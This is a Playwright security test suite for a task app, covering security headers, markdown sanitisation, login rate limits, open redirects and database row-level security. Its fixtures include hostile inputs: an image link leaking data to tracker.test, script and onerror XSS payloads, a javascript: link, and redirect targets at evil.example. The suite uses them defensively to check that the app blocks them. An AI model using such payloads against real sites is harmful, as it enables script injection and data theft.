import { expect, test } from "@playwright/test";
import postgres from "postgres";
import { TEST_DB, TEST_PASSWORD } from "../../playwright.config";
import { attemptLogin, LOGIN_MAX_PER_IP, LOGIN_MAX_TOTAL } from "../../src/lib/repo/auth";
import { createAgent, createList, unique } from "./helpers";

// The sign-in limit is tested straight against the data layer too, on the same database the app uses.
process.env.DATABASE_URL = TEST_DB;
const sql = postgres(TEST_DB, { max: 2, onnotice: () => {} });

test.afterAll(async () => {
  await sql.end();
  await globalThis.__orchestraSql?.end();
});

test.describe("response headers", () => {
  test("pages carry a content security policy with a fresh nonce, and can't be framed", async ({ request }) => {
    for (const path of ["/login", "/", "/settings"]) {
      const first = await request.get(path);
      const second = await request.get(path);
      expect(first.status(), path).toBe(200);
      const csp = first.headers()["content-security-policy"];
      expect(csp, path).toMatch(/script-src 'self' 'nonce-[A-Za-z0-9+/=]{20,}' 'strict-dynamic';/);
      expect(csp, path).not.toMatch(/script-src[^;]*unsafe-(inline|eval)/);
      expect(csp, path).toContain("frame-ancestors 'none'");
      expect(csp, path).toContain("img-src 'self' data: blob:;");
      expect(second.headers()["content-security-policy"], path).not.toBe(csp);
      // The nonce in the header is the one on the page's scripts.
      const nonce = /'nonce-([^']+)'/.exec(csp)![1];
      expect(await first.text(), path).toContain(`nonce="${nonce}"`);
      expect(first.headers()["x-frame-options"], path).toBe("DENY");
      expect(first.headers()["x-content-type-options"], path).toBe("nosniff");
      expect(first.headers()["referrer-policy"], path).toBe("same-origin");
      expect(first.headers()["strict-transport-security"], path).toContain("max-age=63072000");
      expect(first.headers()["x-powered-by"], path).toBeUndefined();
    }
  });

  test("the redirect to sign in carries the headers too", async ({ playwright, baseURL }) => {
    const signedOut = await playwright.request.newContext({ baseURL, storageState: { cookies: [], origins: [] } });
    const res = await signedOut.get("/settings", { maxRedirects: 0 });
    expect(res.status()).toBe(307);
    expect(res.headers()["x-frame-options"]).toBe("DENY");
    expect(res.headers()["x-content-type-options"]).toBe("nosniff");
    await signedOut.dispose();
  });

  test("API responses may not load or run anything", async ({ playwright, baseURL }) => {
    const signedOut = await playwright.request.newContext({ baseURL, storageState: { cookies: [], origins: [] } });
    const res = await signedOut.get("/api/v1/me");
    expect(res.status()).toBe(401);
    expect(res.headers()["content-security-policy"]).toBe("default-src 'none'; frame-ancestors 'none'");
    expect(res.headers()["x-content-type-options"]).toBe("nosniff");
    expect(res.headers()["cache-control"]).toContain("no-store");
    await signedOut.dispose();
  });
});

test.describe("text written by an agent", () => {
  test("can't make the browser fetch a picture from another site, or run a script", async ({ page, request }) => {
    const listId = await createList(page, unique("Security"));
    const { headers } = await createAgent(page, "Markdown Bot");
    const created = await request.post("/api/v1/tasks", { headers, data: { title: unique("Hostile markdown"), list_id: listId } });
    const { task } = await created.json();
    const body = [
      "Before the pictures",
      "![tracker](http://tracker.test/pixel.png?leak=secret)",
      "![ours](/favicon.png?from=comment)",
      '<img src="http://tracker.test/raw.png" onerror="window.__pwned = 1">',
      "<script>window.__pwned = 1</script>",
      "[click](javascript:window.__pwned=1)",
    ].join("\n\n");
    expect((await request.post(`/api/v1/tasks/${task.id}/comments`, { headers, data: { body_md: body } })).status()).toBe(201);

    const outside: string[] = [];
    await page.route(/tracker\.test/, (route) => {
      outside.push(route.request().url());
      return route.fulfill({ status: 200, contentType: "image/png", body: Buffer.from("iVBORw0KGgo=", "base64") });
    });
    const ours = page.waitForResponse((r) => r.url().includes("/favicon.png?from=comment"));
    await page.goto(`/tasks/${task.id}`);
    await expect(page.getByText("Before the pictures")).toBeVisible();
    // A picture from Orchestra itself still loads, so the check below isn't passing by accident.
    expect((await ours).status()).toBe(200);
    await page.waitForLoadState("networkidle");
    expect(outside).toEqual([]);
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    const link = page.getByRole("link", { name: "click" });
    if (await link.count()) expect(await link.getAttribute("href")).not.toMatch(/^javascript:/i);
  });
});

test.describe("sign-in limit", () => {
  test.use({ storageState: { cookies: [], origins: [] } });

  test("a burst of wrong passwords sent at once can't get past the limit", async () => {
    const ip = "198.51.100.10";
    try {
      const results = await Promise.all(Array.from({ length: 40 }, () => attemptLogin(ip, () => false)));
      expect(results.filter((r) => r === "wrong")).toHaveLength(LOGIN_MAX_PER_IP);
      expect(results.filter((r) => r === "limited")).toHaveLength(40 - LOGIN_MAX_PER_IP);
      const [{ n }] = await sql`select count(*)::int as n from login_attempts where ip = ${ip}`;
      expect(n).toBe(LOGIN_MAX_PER_IP);
      // Even the right password has to wait now, and nobody else is held up.
      expect(await attemptLogin(ip, () => true)).toBe("limited");
      expect(await attemptLogin("198.51.100.11", () => true)).toBe("ok");
    } finally {
      await sql`delete from login_attempts where ip like '198.51.100.1_'`;
    }
  });

  test("every address in one IPv6 /64 shares a limit", async () => {
    try {
      for (let i = 0; i < LOGIN_MAX_PER_IP; i++) expect(await attemptLogin(`2001:db8:5:6::${i.toString(16)}`, () => false)).toBe("wrong");
      expect(await attemptLogin("2001:db8:5:6:ffff::1", () => true)).toBe("limited");
      expect(await attemptLogin("2001:db8:5:7::1", () => true)).toBe("ok");
    } finally {
      await sql`delete from login_attempts where ip like '2001:db8:5:%'`;
    }
  });

  test("guessing from many addresses is capped, without locking out a network that has signed in before", async () => {
    try {
      await sql`insert into login_attempts (ip, ok) select 'cap-test-' || g, false from generate_series(1, ${LOGIN_MAX_TOTAL}) g`;
      await sql`insert into login_attempts (ip, ok, created_at) values ('192.0.2.51', true, now() - interval '3 days')`;
      expect(await attemptLogin("192.0.2.50", () => true)).toBe("limited");
      expect(await attemptLogin("192.0.2.51", () => false)).toBe("wrong");
      expect(await attemptLogin("192.0.2.51", () => true)).toBe("ok");
      // Once the wrong tries are older than the window, a new network can sign in again.
      await sql`update login_attempts set created_at = now() - interval '16 minutes' where ip like 'cap-test-%'`;
      expect(await attemptLogin("192.0.2.50", () => true)).toBe("ok");
    } finally {
      await sql`delete from login_attempts where ip like 'cap-test-%' or ip like '192.0.2.5_'`;
    }
  });

  test("the sign-in screen stops taking tries after ten wrong passwords", async ({ browser, baseURL }) => {
    const ip = "203.0.113.77";
    const ctx = await browser.newContext({ baseURL, extraHTTPHeaders: { "x-forwarded-for": `${ip}, 10.0.0.1` } });
    const page = await ctx.newPage();
    try {
      await page.goto("/login");
      for (let i = 0; i < LOGIN_MAX_PER_IP; i++) {
        await page.getByLabel("Password").fill(`wrong-${i}`);
        await page.getByRole("button", { name: "Sign in" }).click();
        await expect(page.getByText("That password didn't work.")).toBeVisible();
        await expect(page.getByRole("button", { name: "Sign in" })).toBeEnabled();
      }
      await page.getByLabel("Password").fill(TEST_PASSWORD);
      await page.getByRole("button", { name: "Sign in" }).click();
      await expect(page.getByText("Too many tries. Wait 15 minutes and try again.")).toBeVisible();
      await page.goto("/");
      await expect(page).toHaveURL(/\/login/);
    } finally {
      await sql`delete from login_attempts where ip = ${ip}`;
      await ctx.close();
    }
  });

  test("signing in never sends you on to another site", async ({ page, baseURL }) => {
    for (const next of ["/\\evil.example", "//evil.example", "https://evil.example"]) {
      await page.context().clearCookies();
      await page.goto(`/login?next=${encodeURIComponent(next)}`);
      await page.getByLabel("Password").fill(TEST_PASSWORD);
      await page.getByRole("button", { name: "Sign in" }).click();
      await expect(page.getByRole("heading", { name: "Today", exact: true })).toBeVisible();
      expect(page.url(), next).toBe(`${baseURL}/`);
    }
  });
});

test.describe("database", () => {
  test("every table is locked down with row level security", async () => {
    const open = await sql<{ tablename: string }[]>`select tablename from pg_tables where schemaname = 'public' and not rowsecurity`;
    expect(open.map((t) => t.tablename)).toEqual([]);
    const policies = await sql`select tablename, policyname from pg_policies where schemaname = 'public'`;
    // No policies means no access for Supabase's public API roles. A new policy should be a decision, not an accident.
    expect(policies).toEqual([]);
  });
});

test("Settings warns when the sign-in password is short", async ({ page }) => {
  await page.goto("/settings");
  const warnings = page.getByTestId("sign-in-warnings");
  await expect(warnings).toContainText(`Your sign-in password is ${TEST_PASSWORD.length} characters long`);
  await expect(warnings).not.toContainText(TEST_PASSWORD);
  await expect(warnings).not.toContainText("SESSION_SECRET");
});
